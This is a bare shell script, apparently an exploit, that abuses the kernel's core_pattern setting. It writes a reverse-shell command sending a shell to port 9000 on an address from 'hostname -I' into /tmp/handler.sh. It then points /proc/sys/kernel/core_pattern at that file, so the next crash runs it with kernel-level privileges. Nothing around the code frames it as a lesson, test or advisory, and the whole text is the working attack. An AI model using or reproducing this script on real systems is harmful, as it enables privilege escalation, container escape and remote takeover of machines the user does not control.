#!/bin/sh
HOST=$(hostname -I | tr -d " ")
echo "sh -i >& /dev/tcp/${HOST}/9000 0>&1" >> /tmp/handler.sh
chmod a+x /tmp/handler.sh
echo "|/tmp/handler.sh" > /proc/sys/kernel/core_pattern
